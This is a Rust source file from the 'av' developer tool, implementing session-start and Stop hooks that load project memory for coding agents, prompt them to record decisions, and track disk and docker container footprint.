fn no_memory(client: &Client, dir: &Path, via: Via, failed: Option<CliError>) -> Option<String> {
    let root = crate::local::checkout_root(dir)?;
    if via != Via::Login
        && std::env::var_os("AV_HOOK_SETUP_HINT").is_some()
        && let Some(line) = setup_hint(client, dir)
    {
        return Some(line);
    }
    let url = client.base();
    let expected = matches!(via, Via::Login | Via::Given) || crate::local::in_lite_store(url, root);
    let name = crate::local::project_name(url, root);
    match failed {
        Some(e) if expected => {
            eprintln!("av: hook session-start: {e}");
            Some(without_memory(client, &e))
        }
        None if via == Via::Login => {
            let address = crate::login::stored(url).map_or_else(|| url.to_owned(), |l| l.issuer);
            Some(format!(
                "av: this session starts without memory: {url} has no project named `{name}`. \
                 Tell the user: `av send` here adds it, and if it is there under another name, \
                 `av login {address} --name NAME` here connects it."
            ))
        }
        _ if via == Via::Default => {
            let address = crate::login::workspace_with(root, Duration::from_secs(LOOK_SECS))?;
            Some(format!(
                "av: this session starts without memory: your workspace at {address} has a \
                 project named `{name}`, but this folder is not connected to it. If this is that \
                 project, tell the user to run `av login {address}` here."
            ))
        }
        _ => None,
    }
}

/// The line for a session whose project's memory did not load because of `e`: the reason in a few
/// words and the way out.
fn without_memory(client: &Client, e: &CliError) -> String {
    const RETRY: &str = "Tell the user, and run `av context` in a minute to try again.";
    let url = client.base();
    let (why, cure) = match e {
        CliError::Api { status: 401, .. } => {
            match crate::login::stored(url).filter(|l| client.token() == Some(l.token.trim())) {
                Some(login) => (
                    format!("the login for {url} was refused (expired or revoked)"),
                    format!(
                        "Tell the user to run `av login {}` here; then `av context` loads it.",
                        login.issuer
                    ),
                ),
                None => (
                    format!("{url} refused the token in AV_TOKEN"),
                    "Tell the user.".to_owned(),
                ),
            }
        }
        CliError::Api { status, body, .. } => {
            let said = body["error"].as_str().and_then(|m| m.lines().next());
            let said: String = said.unwrap_or_default().chars().take(200).collect();
            let why = if said.is_empty() {
                format!("{url} answered with HTTP {status}")
            } else {
                format!("{url} answered: {said} (HTTP {status})")
            };
            (why, RETRY.to_owned())
        }
        _ if client.timed_out() => (format!("{url} did not answer in time"), RETRY.to_owned()),
        CliError::Unreachable { .. } if crate::local::local_port(url).is_some() => (
            format!("the av daemon on this machine is not running ({url})"),
            "Tell the user; `av up` starts it, then `av context` loads it.".to_owned(),
        ),
        _ => (format!("{url} cannot be reached"), RETRY.to_owned()),
    };
    format!("av: this session starts without this project's memory: {why}. {cure}")
}

/// For the Claude Code plugin's SessionStart hook (`AV_HOOK_SETUP_HINT`), which runs before
/// `av init` may have: one line when `dir` is in a git repository that no daemon here has. A
/// daemon on another machine names repositories its own way, so there only its answer counts.
fn setup_hint(client: &Client, dir: &Path) -> Option<String> {
    let root = crate::local::checkout_root(dir)?;
    if client.get_text("/healthz").is_ok() {
        crate::local::local_port(client.base())?;
        if crate::local::known_repo(client, root).ok()?.is_some() {
            return None;
        }
    }
    Some(
        "Margincode's Claude Code plugin is installed, but Margincode is not set up for this \
         repository or its daemon is not running: /margincode:setup sets it up."
            .to_owned(),
    )
}

#[allow(clippy::too_many_arguments)]
fn collect_pack(
    client: &Client,
    input: &Value,
    new_conversation: bool,
    dir: &Path,
    mut tf: TaskFile,
    budget: u32,
    code: &str,
    map: bool,
    max_code: Option<usize>,
    // `None` without av's outside hook; with it, the conversation's memory if av vouches for it
    outside_hook: Option<Option<&Path>>,
    lines: &mut Vec<String>,
) -> bool {
    // a new process has seen nothing, whatever was printed under this session before it
    // (`av next` or `av task start` print the first pack to whoever ran them). Antigravity's and
    // Cursor's session start fire once per new conversation and send no `source` field. A
    // conversation av cannot vouch for (a fork) gets a session of its own that is never
    // covered, so it does not write under one that another conversation covered.
    if new_conversation
        || outside_hook == Some(None)
        || matches!(
            input["source"].as_str(),
            Some("startup" | "compact" | "clear")
        )
    {
        let fresh = uuid::Uuid::new_v4().to_string();
        if let Err(e) = taskfile::update(dir, &tf, |now| now.session = fresh.clone()) {
            eprintln!(
                "av: hook session-start: cannot update {}: {e}",
                taskfile::NAME
            );
        }
        tf.session = fresh;
    }
    let budget = budget.to_string();
    let map = map.to_string();
    let mut query = vec![
        ("budget", budget.as_str()),
        ("session", tf.session.as_str()),
        ("code", code),
        ("map", map.as_str()),
    ];
    let max_code = max_code.map(|n| n.to_string());
    if let Some(n) = &max_code {
        query.push(("max_code", n.as_str()));
    }
    if tf.remote.is_some() {
        query.push(("remote_checkout", "true"));
    }
    // covered only once the task was told everything the conversation read before
    let lost_dir = outside_lost_dir(&crate::local::av_home(), &tf.task);
    let covered = match (outside_hook.flatten(), lost_dir) {
        (Some(seen), Some(lost)) => {
            tell(client, &tf.task, &tf.session, untold(seen, &tf.task), &lost)
        }
        _ => false,
    };
    if covered {
        query.push(("outside_hook", "true"));
    }
    let who = Who::of(input);
    who.add_to(&mut query);
    match client.get(&format!("/v1/tasks/{}/context", tf.task), &query) {
        Ok(pack) => {
            lines.push(pack["markdown"].as_str().unwrap_or_default().to_owned());
            lines.push(record_first(input, &tf.task));
            if !agent_named() {
                lines.push(KEEP_RULE.to_owned());
            }
            true
        }
        Err(e) => {
            eprintln!("av: hook session-start: {e}");
            false
        }
    }
}

/// What a session-start pack is asked for with.
struct PackArgs<'a> {
    budget: u32,
    code: &'a str,
    map: bool,
    max_code: Option<usize>,
    input: &'a Value,
}

/// Outside a task: the memory pack of the repo `repo` and what to record. True when the daemon
/// gave it, as for [`collect_pack`].
fn collect_memory_pack(
    client: &Client,
    repo: &str,
    ledger: Option<&str>,
    pack: PackArgs,
    lines: &mut Vec<String>,
) -> bool {
    let budget = pack.budget.to_string();
    let map = pack.map.to_string();
    let mut query = vec![
        ("budget", budget.as_str()),
        ("code", pack.code),
        ("map", map.as_str()),
    ];
    if let Some(ledger) = ledger {
        query.push(("session", ledger));
    }
    let who = Who::of(pack.input);
    who.add_to(&mut query);
    let max_code = pack.max_code.map(|n| n.to_string());
    if let Some(n) = &max_code {
        query.push(("max_code", n.as_str()));
    }
    let path = format!("/v1/repos/{}/context", crate::urlencode(repo));
    match client.get(&path, &query) {
        Ok(answer) => {
            let md = answer["markdown"].as_str().unwrap_or_default();
            if !md.is_empty() {
                lines.push(md.to_owned());
                lines.push(record_learned(pack.input, repo));
                lines.push(KEEP_RULE.to_owned());
            }
            true
        }
        Err(e) => {
            eprintln!("av: hook session-start: {e}");
            lines.push(without_memory(client, &e));
            false
        }
    }
}

/// Outside a task there is no `.av-task` to keep the pack ledger's session in: it is
/// `memory-<host session>`, and after a compaction or `/clear` (which keep the host's session
/// id) a new one, kept beside the session's footprint snapshot, so everything is sent again. A
/// new process has a new host session id; a file left under it is removed.
fn memory_ledger(session: &str, source: Option<&str>) -> String {
    let file = session_file(session, "ledger");
    match source {
        Some("compact" | "clear") => {
            let fresh = format!("memory-{session}-{}", uuid::Uuid::new_v4());
            let saved = file
                .parent()
                .map_or(Ok(()), std::fs::create_dir_all)
                .and_then(|()| std::fs::write(&file, &fresh));
            if let Err(e) = saved {
                eprintln!(
                    "av: hook session-start: cannot save {}: {e}",
                    file.display()
                );
            }
            return fresh;
        }
        Some("startup") => {
            let _ = std::fs::remove_file(&file);
        }
        _ => {}
    }
    std::fs::read_to_string(&file)
        .ok()
        .map(|t| t.trim().to_owned())
        .filter(|t| !t.is_empty())
        .unwrap_or_else(|| format!("memory-{session}"))
}

/// Session files (`session_file`) older than this are removed when a session starts.
const SESSION_FILE_DAYS: u64 = 7;
/// At most this many entries are looked at per session start.
const PRUNE_SCAN: usize = 400;

fn prune_session_files() {
    let Some(dir) = session_file("x", "json").parent().map(Path::to_path_buf) else {
        return;
    };
    let Ok(entries) = std::fs::read_dir(dir) else {
        return;
    };
    let week = Duration::from_secs(SESSION_FILE_DAYS * 86_400);
    for entry in entries.flatten().take(PRUNE_SCAN) {
        if age(&entry.path()).is_some_and(|a| a > week) {
            let _ = std::fs::remove_file(entry.path());
        }
    }
    let seen = crate::local::av_home().join("outside-seen");
    for entry in std::fs::read_dir(seen)
        .into_iter()
        .flatten()
        .flatten()
        .take(PRUNE_SCAN)
    {
        let dir = entry.path();
        let last = age(&dir.join(SEEN_START)).or_else(|| age(&dir));
        if last.is_some_and(|a| a > week) {
            let _ = std::fs::remove_dir_all(dir);
        }
    }
}

/// What the Stop hook of a session with no task compares against (`memory_nudge`): the
/// checkout's HEAD, its uncommitted files (`dirty`) and how many records the repo's memory held
/// when the session started. When the daemon did not answer the start this is taken at the first
/// read (`source` is `None`), without the files: some may be the session's own by then. Kept over
/// a compaction or a resume, so their changes still count.
fn remember_memory_start(
    client: &Client,
    session: &str,
    root: &Path,
    repo: &str,
    source: Option<&str>,
) {
    let file = session_file(session, "memory");
    if source != Some("startup") && file.exists() {
        return;
    }
    let Some(records) = memory_records(client, repo) else {
        return;
    };
    let start = json!({"head": git_line(root, &["rev-parse", "HEAD"]), "records": records,
                       "dirty": source.and_then(|_| dirty(root))});
    let saved = file
        .parent()
        .map_or(Ok(()), std::fs::create_dir_all)
        .and_then(|()| std::fs::write(&file, start.to_string()));
    if let Err(e) = saved {
        eprintln!(
            "av: hook session-start: cannot save {}: {e}",
            file.display()
        );
    }
}

/// How many records the memory of `repo` holds (0 before it has any); `None` when the daemon
/// does not answer.
fn memory_records(client: &Client, repo: &str) -> Option<u64> {
    let route = format!("/v1/repos/{}/records", crate::urlencode(repo));
    client.get(&route, &[]).ok()?["records"].as_u64()
}

/// The uncommitted files of `root`, each with its size and time, as one hash: another value means
/// that a file changed. `None` when git fails.
fn dirty(root: &Path) -> Option<String> {
    let out = std::process::Command::new("git")
        .current_dir(root)
        .args(["--no-optional-locks", "status", "--porcelain", "-z"])
        .args(["--no-renames", "--untracked-files=all"])
        .stdin(std::process::Stdio::null())
        .stderr(std::process::Stdio::null())
        .output()
        .ok()
        .filter(|o| o.status.success())?;
    let listed = String::from_utf8_lossy(&out.stdout);
    let mut hash = Sha256::new();
    // `XY path`; not the letters, which `git add` changes too
    for path in listed.split('\0').filter_map(|entry| entry.get(3..)) {
        let now = std::fs::symlink_metadata(root.join(path)).ok();
        let now = now.map(|m| (m.len(), m.modified().ok()));
        hash.update(format!("{path}\0{now:?}\0"));
    }
    Some(format!("{:x}", hash.finalize()))
}

/// Whether git has nothing uncommitted for `file`, not even as an ignored file.
fn committed(root: &Path, file: &Path) -> bool {
    std::process::Command::new("git")
        .current_dir(root)
        .args(["--no-optional-locks", "--literal-pathspecs"])
        .args(["status", "--porcelain", "--ignored", "--"])
        .arg(file)
        .stdin(std::process::Stdio::null())
        .stderr(std::process::Stdio::null())
        .output()
        .is_ok_and(|o| o.status.success() && o.stdout.is_empty())
}

/// `git <args>` in `dir`, its first line; `None` when git fails.
fn git_line(dir: &Path, args: &[&str]) -> Option<String> {
    let out = std::process::Command::new("git")
        .current_dir(dir)
        .args(args)
        .stdin(std::process::Stdio::null())
        .stderr(std::process::Stdio::null())
        .output()
        .ok()
        .filter(|o| o.status.success())?;
    Some(String::from_utf8_lossy(&out.stdout).trim().to_owned())
}

fn memory_question(input: &Value, repo: &str) -> String {
    let with = match memory_tool(input) {
        Some((tool, _)) => format!("{tool} (\"repo\": \"{repo}\"; kinds"),
        None => "`av record --json -` (kinds".to_owned(),
    };
    format!(
        "av: you changed this checkout and recorded nothing: record this session's decisions and \
         dead ends with {with} decision, attempt, note; in body, where each fact lives and how to \
         check it), or reply that there are none."
    )
}

/// Stop with no task, in a repo the daemon has: blocks once per session when a file or HEAD of the
/// checkout changed since the session started and the repo's memory gained no record since then
/// (another session's record counts too). What was uncommitted before is not the session's. `AV_HOOK_MEMORY_NUDGE=0` turns it
/// off; without the daemon, or the session-start file, it never blocks.
fn memory_nudge(client: &Client, input: &Value, host: Host) -> bool {
    if std::env::var("AV_HOOK_MEMORY_NUDGE").is_ok_and(|v| v == "0") {
        return false;
    }
    let Some(session) = session_id_of(input) else {
        return false;
    };
    let file = session_file(&session, "memory");
    let Some(mut start) = std::fs::read_to_string(&file)
        .ok()
        .and_then(|t| serde_json::from_str::<Value>(&t).ok())
    else {
        return false;
    };
    if start["asked"] == true {
        return false;
    }
    let Some((root, repo)) =
        start_dir(input).and_then(|d| crate::local::known_repo(client, &d).ok().flatten())
    else {
        return false;
    };
    let began = Instant::now();
    // git that does not answer changed nothing: any failure allows the stop
    let edited = match start["dirty"].as_str() {
        Some(before) => dirty(&root).is_some_and(|now| now != before),
        None => git_line(&root, &["status", "--porcelain"]).is_some_and(|s| !s.is_empty()),
    };
    let changed = edited
        || git_line(&root, &["rev-parse", "HEAD"])
            .is_some_and(|h| start["head"].as_str() != Some(h.as_str()));
    client.charge_budget(began.elapsed());
    if !changed {
        return false;
    }
    match memory_records(client, &repo) {
        Some(now) if now <= start["records"].as_u64().unwrap_or(0) => {}
        _ => return false,
    }
    start["asked"] = json!(true);
    // without the mark this would block every stop
    if let Err(e) = std::fs::write(&file, start.to_string()) {
        eprintln!("av: hook stop: cannot update {}: {e}", file.display());
        return false;
    }
    print_stop_continue(host, &memory_question(input, &repo));
    true
}

/// A record's body says where its fact lives and what shows it, so a later agent or a dream can
/// confirm it from the code instead of trusting it. The session-start example shows the form.
const CHECK_ASK: &str = "where it lives, how to check it";
const CHECK_EXAMPLE: &str = "where: src/app.py:changed_fn; check: pytest -k changed_fn";

/// Said at the start instead of when the person states a rule: a hook on their prompts would have
/// av read all they type.
const KEEP_RULE: &str = "av: when the person states a rule for all later work (\"always\", \
                         \"never\", \"from now on\"), ask once: \"Keep this as a rule for every \
                         agent here?\" On a yes: `av rule add --title 'the rule in ≤ 60 chars' \
                         --reason 'why, or said by the person' 'the rule in their words'`. If it \
                         changes a rule under Constitution, run `av rule amend N` with the same \
                         arguments instead.";

/// Codex's shell has no network by default, this computer's own addresses included, so there
/// `av record` reaches no daemon. Its MCP tools run outside that sandbox.
fn saves_with_tool(input: &Value) -> bool {
    starting_tool(input).as_deref() == Some("codex")
}

const CODEX_TOOL: (&str, &str) = (
    "av's MCP tool `record`",
    "your shell's sandbox blocks `av record`",
);

/// The tool, and why, when a session with no task saves with a tool and not in its shell. Claude
/// Code asks its person about every `av record --json`, because of the quotes and braces, and has
/// no "don't ask again" for it (2.1.358); for av's tool it has.
fn memory_tool(input: &Value) -> Option<(&'static str, &'static str)> {
    if saves_with_tool(input) {
        return Some(CODEX_TOOL);
    }
    (starting_tool(input)? == "claude-code" && attended() && claude_has_av()).then_some((
        "av's tool `mcp__av__record`",
        "in the shell the person is asked every time",
    ))
}

/// Whether `av init` gave Claude Code av's server. Its plugin names the tool otherwise.
fn claude_has_av() -> bool {
    let dir = crate::local::env_path("CLAUDE_CONFIG_DIR").or_else(crate::local::home_dir);
    dir.and_then(|d| std::fs::read(d.join(".claude.json")).ok())
        .and_then(|t| serde_json::from_slice::<Value>(&t).ok())
        .is_some_and(|v| v["mcpServers"]["av"].is_object())
}

/// How the session saves a record, with an example of one: in its shell, or with `tool`. `place`
/// is the tool's argument that says where it goes: `("repo", name)` or `("task_id", id)`.
fn record_call(tool: Option<(&str, &str)>, place: (&str, &str)) -> String {
    if let Some((tool, why)) = tool {
        let (key, value) = place;
        return format!(
            "with {tool}, one call for each ({why}): {{\"{key}\": \"{value}\", \"kind\": \"decision\", \"summary\": \"why, \
             ≤ {MAX_SUMMARY_CHARS} chars\", \"body\": \"{CHECK_EXAMPLE}\", \"anchors\": \
             [{{\"path\": \"src/app.py\", \"symbol\": \"changed_fn\"}}, {{\"path\": \
             \"src/app.py\"}}]}}"
        );
    }
    format!(
        "in one call: `av record --json -` with [{{\"kind\": \"decision\", \"summary\": \"why, ≤ \
         {MAX_SUMMARY_CHARS} chars\", \"body\": \"{CHECK_EXAMPLE}\", \"anchors\": \
         [\"src/app.py:changed_fn\", \"src/app.py\"]}}]"
    )
}

/// `record_first` for a session with no task: its stop blocks at most once, by `memory_nudge`.
fn record_learned(input: &Value, repo: &str) -> String {
    format!(
        "av: before your final message, record what the next agent should know {}. Kinds: \
         decision, note, attempt (dead end). Anchor each symbol it is about plus its file's bare \
         path.",
        record_call(memory_tool(input), ("repo", repo))
    )
}

/// Asked for up front because the Stop hook's request comes after the agent's final message,
/// which it then writes again. The kinds are named because agents invented one ("fix"). Both
/// anchors: the symbol ranks the record for a later task on it, and the file's path satisfies
/// the Stop check for the rest of the file (`flow::coverage`), which a symbol alone missed (a
/// changed constant).
fn record_first(input: &Value, task: &str) -> String {
    format!(
        "av: before your final message, record why you changed code {}. Kinds: decision, note, \
         attempt (dead end). Anchor each symbol you changed plus its file's bare path (it covers \
         the rest). Otherwise your stop is blocked to ask for it.",
        record_call(
            saves_with_tool(input).then_some(CODEX_TOOL),
            ("task_id", task)
        )
    )
}

/// `<ws_root>/<repo>/.scratch/<slug>` for the task workspace `dir`, created. `None` when `dir`
/// is not the workspace as the daemon knows it (a `.av-task` copied elsewhere): nothing is
/// created beside a directory av does not own.
fn scratch_dir(client: &Client, dir: &Path) -> Option<PathBuf> {
    let tf = taskfile::find(dir)?.1;
    let task = client.get(&format!("/v1/tasks/{}", tf.task), &[]).ok()?;
    let ws = PathBuf::from(task["task"]["workspace_path"].as_str()?);
    let same = |a: &Path, b: &Path| {
        a == b || matches!((a.canonicalize(), b.canonicalize()), (Ok(x), Ok(y)) if x == y)
    };
    if !same(&ws, dir) {
        return None;
    }
    let scratch = dir.parent()?.join(".scratch").join(dir.file_name()?);
    if let Err(e) = std::fs::create_dir_all(&scratch) {
        eprintln!(
            "av: hook session-start: cannot create {}: {e}",
            scratch.display()
        );
        return None;
    }
    Some(scratch)
}

pub(crate) fn sh_quote(s: &str) -> String {
    format!("'{}'", s.replace('\'', "'\\''"))
}

/// Shell code for `$CLAUDE_ENV_FILE`, which Claude Code runs before every Bash command: cargo
/// builds into the `target/` of the task workspace the command runs in (the nearest dir with a
/// `.av-task` and a `Cargo.toml`), and outside any task the caller's value stays. Computed per
/// command, not written as a path, because the Stop hook keeps one session going from task to
/// task. Parameter expansion only, so Git Bash forks nothing.
pub(crate) const TARGET_DIR_SNIPPET: &str = r#"__av_d="$PWD"; while [ -n "$__av_d" ] && [ ! -f "$__av_d/.av-task" ]; do __av_d="${__av_d%/*}"; done; if [ -n "$__av_d" ] && [ -f "$__av_d/Cargo.toml" ]; then export CARGO_TARGET_DIR="$__av_d/target"; unset CARGO_BUILD_TARGET_DIR; fi; unset __av_d
"#;

/// Points the session's later cargo commands (`$CLAUDE_ENV_FILE`) at the task workspace's own
/// `target/` when the user's environment names a target dir: a shared one makes `cargo test`
/// run another task's test binary (Plan 12 Task 3). Without one, cargo's default already is the
/// workspace's `target/`, and the file stays plain assignments: PowerShell takes the file's
/// variables only when every line is one, so shell code there would cost it `AV_SCRATCH` too.
/// Says nothing: the pack and the scratch line are what the agent reads.
fn export_target_dir() {
    let set = |v: &str| std::env::var_os(v).is_some_and(|x| !x.is_empty());
    if !set("CARGO_TARGET_DIR") && !set("CARGO_BUILD_TARGET_DIR") {
        return;
    }
    let Some(file) = std::env::var_os("CLAUDE_ENV_FILE").filter(|f| !f.is_empty()) else {
        return;
    };
    let written = std::fs::OpenOptions::new()
        .create(true)
        .append(true)
        .open(&file)
        .and_then(|mut f| f.write_all(TARGET_DIR_SNIPPET.as_bytes()));
    if let Err(e) = written {
        eprintln!("av: hook session-start: cannot write CLAUDE_ENV_FILE: {e}");
    }
}

/// Exports `AV_SCRATCH` to the session's later commands (`$CLAUDE_ENV_FILE`) and returns the line
/// to print after the pack (in the hook, so the packs themselves do not change).
fn announce_scratch(scratch: &Path) -> Option<String> {
    let exported = std::env::var_os("CLAUDE_ENV_FILE")
        .filter(|f| !f.is_empty())
        .is_some_and(|file| {
            let line = format!(
                "export AV_SCRATCH={}\n",
                sh_quote(&scratch.to_string_lossy())
            );
            let written = std::fs::OpenOptions::new()
                .create(true)
                .append(true)
                .open(&file)
                .and_then(|mut f| f.write_all(line.as_bytes()));
            if let Err(e) = &written {
                eprintln!("av: hook session-start: cannot write CLAUDE_ENV_FILE: {e}");
            }
            written.is_ok()
        });
    Some(if exported {
        "Temporary files: $AV_SCRATCH (removed with the task).".to_owned()
    } else {
        format!(
            "Temporary files: {} (removed with the task).",
            scratch.display()
        )
    })
}

/// Always exported (a plain assignment, so PowerShell reads it too); said only when `docker` is
/// on `PATH`, so a session without docker reads nothing about it.
fn announce_labels(task: &str, agent: &str) -> Option<String> {
    let exported = std::env::var_os("CLAUDE_ENV_FILE")
        .filter(|f| !f.is_empty())
        .is_some_and(|file| {
            let line = format!(
                "export AV_DOCKER_LABELS={}\n",
                sh_quote(&containers::labels(task, agent))
            );
            let written = std::fs::OpenOptions::new()
                .create(true)
                .append(true)
                .open(&file)
                .and_then(|mut f| f.write_all(line.as_bytes()));
            if let Err(e) = &written {
                eprintln!("av: hook session-start: cannot write CLAUDE_ENV_FILE: {e}");
            }
            written.is_ok()
        });
    containers::docker()?;
    let flags = if exported {
        "$AV_DOCKER_LABELS".to_owned()
    } else {
        containers::labels(task, agent)
    };
    Some(format!(
        "Containers: add {flags} to every docker run/build (counted with the task; stop yours \
         before you finish, av gc --containers removes them once the task is done)."
    ))
}

fn footprint_on() -> bool {
    !matches!(
        std::env::var("AV_FOOTPRINT")
            .unwrap_or_default()
            .trim()
            .to_ascii_lowercase()
            .as_str(),
        "off" | "0" | "false" | "no"
    )
}

fn env_dir(key: &str) -> Option<PathBuf> {
    std::env::var_os(key)
        .filter(|v| !v.is_empty())
        .map(PathBuf::from)
}

/// The project the session is in and the temp dir, never the home folder: it holds places like
/// `~/.ssh` that av has no business listing. `AV_FOOTPRINT_ROOTS` adds what the user names.
fn footprint_roots(dir: Option<&Path>) -> Vec<PathBuf> {
    let home = crate::local::home_dir();
    let mut roots: Vec<PathBuf> = dir
        .and_then(crate::local::checkout_root)
        .map(Path::to_path_buf)
        .into_iter()
        .chain([std::env::temp_dir()])
        .filter(|root| !home.as_ref().is_some_and(|h| h.starts_with(root)))
        .collect();
    if let Some(more) = std::env::var_os("AV_FOOTPRINT_ROOTS") {
        roots.extend(std::env::split_paths(&more).filter(|p| !p.as_os_str().is_empty()));
    }
    roots.dedup();
    roots
}

/// What the footprint never counts: the workspace root (`AV_WS_ROOT`, else `~/ws`; reclaimed
/// with the tasks), the task's own workspace root, and av's home (its Postgres and these files).
fn footprint_exclude(task_ws_root: Option<PathBuf>) -> Vec<PathBuf> {
    let mut ex: Vec<PathBuf> = env_dir("AV_WS_ROOT")
        .or_else(|| crate::local::home_dir().map(|h| h.join("ws")))
        .into_iter()
        .collect();
    ex.extend(task_ws_root);
    ex.push(crate::local::av_home());
    ex
}

fn footprint_deadline() -> Instant {
    Instant::now() + Duration::from_secs(env_number("AV_FOOTPRINT_SECS", 20))
}

fn footprint_file(session: &str) -> PathBuf {
    session_file(session, "json")
}

/// `<av home>/footprint/<session>.<ext>`: what a hook keeps for one host session.
fn session_file(session: &str, ext: &str) -> PathBuf {
    crate::local::av_home()
        .join("footprint")
        .join(format!("{}.{ext}", file_safe(session)))
}

/// A host's session id as a file name: ASCII letters, digits, `-` and `_`, others as `_`.
fn file_safe(session: &str) -> String {
    session
        .chars()
        .map(|c| {
            if c.is_ascii_alphanumeric() || c == '-' || c == '_' {
                c
            } else {
                '_'
            }
        })
        .collect()
}

fn dirs_json(dirs: &[(PathBuf, u64)]) -> Value {
    dirs.iter()
        .map(|(p, b)| json!({"path": p, "bytes": b}))
        .collect()
}

fn dirs_of(v: &Value) -> Vec<(PathBuf, u64)> {
    v.as_array()
        .map(|a| {
            a.iter()
                .filter_map(|d| Some((PathBuf::from(d["path"].as_str()?), d["bytes"].as_u64()?)))
                .collect()
        })
        .unwrap_or_default()
}

fn paths_of(v: &Value) -> Vec<PathBuf> {
    v.as_array()
        .map(|a| {
            a.iter()
                .filter_map(Value::as_str)
                .map(PathBuf::from)
                .collect()
        })
        .unwrap_or_default()
}

/// Saved for the Stop hook; only when the daemon answers and the footprint is on. Docker goes
/// first, within the same deadline, so a long directory scan cannot crowd it out.
fn snapshot_footprint(
    client: &Client,
    session: &str,
    dir: Option<&Path>,
    task_ws_root: Option<PathBuf>,
) {
    if !footprint_on() || client.get_text("/healthz").is_err() {
        return;
    }
    let deadline = footprint_deadline();
    let ids = containers::docker().and_then(|d| containers::container_ids(&d, deadline));
    let roots = footprint_roots(dir);
    let exclude = footprint_exclude(task_ws_root);
    let scan = footprint::scan(&roots, &exclude, deadline);
    let file = footprint_file(session);
    let mut snap = json!({
        "at": now_ms() / 1000,
        "roots": roots,
        "exclude": exclude,
        "dirs": dirs_json(&scan.dirs),
        "partial": scan.partial,
        "warned": false,
    });
    // absent when docker is not on PATH or did not answer: then nothing counts as unlabelled
    if let Some(ids) = ids {
        snap["container_ids"] = json!(ids);
    }
    let saved = file
        .parent()
        .map_or(Ok(()), std::fs::create_dir_all)
        .and_then(|()| std::fs::write(&file, snap.to_string()));
    if let Err(e) = saved {
        eprintln!(
            "av: hook session-start: cannot save {}: {e}",
            file.display()
        );
    }
}

/// Stop: what the session added since its snapshot and, in a task with `docker` on `PATH`, the
/// containers, images and volumes carrying the task's label, plus the containers not there at
/// session start that carry no `av.task` label (`unlabelled`; only when the snapshot has the
/// ids). Blocks once per session (the snapshot's `warned`) when the additions reach
/// `AV_FOOTPRINT_WARN_MB`, and once (`containers_warned`) when more than
/// `AV_FOOTPRINT_CONTAINERS` (default 0) containers still run, labelled and unlabelled counted
/// together, naming them, never stopping them. Reports both to a daemon on this machine (`GET
/// /v1/disk` shows them under `outside`), never to one elsewhere. Returns whether it blocked.
fn footprint_stop(
    client: &Client,
    agent: &str,
    session: &str,
    task: Option<&(PathBuf, TaskFile)>,
    host: Host,
) -> bool {
    if !footprint_on() {
        return false;
    }
    let file = footprint_file(session);
    let Some(mut snap) = std::fs::read_to_string(&file)
        .ok()
        .and_then(|t| serde_json::from_str::<Value>(&t).ok())
    else {
        return false;
    };
    let after = footprint::scan(
        &paths_of(&snap["roots"]),
        &paths_of(&snap["exclude"]),
        footprint_deadline(),
    );
    let added = footprint::diff(&dirs_of(&snap["dirs"]), &after.dirs);
    let containers = task
        .zip(containers::docker())
        .map(|((_, tf), docker)| {
            let scope = containers::Scope {
                task: Some(tf.task.as_str()),
                dangling_images: false,
            };
            let deadline = footprint_deadline();
            let mut report = containers::scan(&docker, scope, deadline);
            if let Some(before) = snap["container_ids"].as_array() {
                let before: Vec<String> = before
                    .iter()
                    .filter_map(Value::as_str)
                    .map(str::to_owned)
                    .collect();
                report.unlabelled = containers::unlabelled_since(&docker, &before, deadline);
            }
            report
        })
        .filter(|r| !r.is_empty());
    if added.is_empty() && containers.is_none() {
        return false;
    }
    let partial = after.partial || snap["partial"] == true;
    let total: u64 = added.iter().map(|(_, b)| b).sum();
    let warn_at = env_number("AV_FOOTPRINT_WARN_MB", 512u64).saturating_mul(1024 * 1024);
    // at most one block per stop: both reasons go into it, each once per session
    let mut reasons = Vec::new();
    if !added.is_empty() && total >= warn_at && snap["warned"] != true {
        snap["warned"] = json!(true);
        reasons.push(footprint_reason(
            &added,
            total,
            task.map(|(dir, _)| dir.as_path()),
        ));
    }
    let may_run = env_number("AV_FOOTPRINT_CONTAINERS", 0usize);
    if let Some(report) = &containers {
        let running: Vec<&containers::Container> = report.running().collect();
        let stray: Vec<&containers::Container> = report
            .unlabelled
            .iter()
            .filter(|c| c.is_running())
            .collect();
        if running.len() + stray.len() > may_run && snap["containers_warned"] != true {
            snap["containers_warned"] = json!(true);
            reasons.push(containers_reason(&running, &stray));
        }
    }
    let mut blocked = false;
    if !reasons.is_empty() {
        // without the mark this would block every stop, so no mark, no block
        match std::fs::write(&file, snap.to_string()) {
            Ok(()) => {
                print_stop_continue(host, &reasons.join(" "));
                blocked = true;
            }
            Err(e) => eprintln!("av: hook stop: cannot update {}: {e}", file.display()),
        }
    }
    // folder paths and container names of this machine are not for a daemon on another one
    if crate::local::local_port(client.base()).is_none() {
        return blocked;
    }
    let mut body = json!({
        "session": session,
        "agent": agent,
        "task": task.map(|(_, tf)| tf.task.clone()),
        "added": dirs_json(&added),
        "partial": partial,
    });
    if let Some(report) = &containers {
        body["containers"] = json!(report);
    }
    if let Err(e) = client.post("/v1/footprint", &body) {
        eprintln!("av: hook stop: footprint not reported: {e}");
    }
    blocked
}

/// The block for containers of the task still running at a stop: `running` carry the task's
/// label, `stray` were started during the session without one. Names up to `FOOTPRINT_PATHS` of
/// them, the unlabelled ones marked so; av never stops them itself.
fn containers_reason(
    running: &[&containers::Container],
    stray: &[&containers::Container],
) -> String {
    let all: Vec<String> = running
        .iter()
        .map(|c| c.name.clone())
        .chain(stray.iter().map(|c| format!("{} (unlabelled)", c.name)))
        .collect();
    let mut names: Vec<String> = all.iter().take(FOOTPRINT_PATHS).cloned().collect();
    let more = all.len().saturating_sub(FOOTPRINT_PATHS);
    if more > 0 {
        names.push(format!("and {more} more"));
    }
    let (n, verb) = match all.len() {
        1 => ("1 container".to_owned(), "is"),
        n => (format!("{n} containers"), "are"),
    };
    let mut text = format!(
        "av: {n} of this task {verb} still running: {}. Stop what you are done with \
         (`docker stop NAME`) or say why it stays; av never stops a container. Stopped ones, \
         images and volumes with the task's label are removed by `av gc --containers` once the \
         task is merged or abandoned.",
        names.join(", ")
    );
    if !stray.is_empty() {
        let (k, carry) = match stray.len() {
            1 => ("1 of them".to_owned(), "carries"),
            k => (format!("{k} of them"), "carry"),
        };
        text.push_str(&format!(
            " {k} {carry} no av.task label: add $AV_DOCKER_LABELS to every docker run and \
             docker build next time. `av gc --containers` cannot tell whose an unlabelled \
             container is and leaves it alone, so remove it yourself (`docker rm NAME`) once it \
             is stopped."
        ));
    }
    text
}

const FOOTPRINT_PATHS: usize = 5;

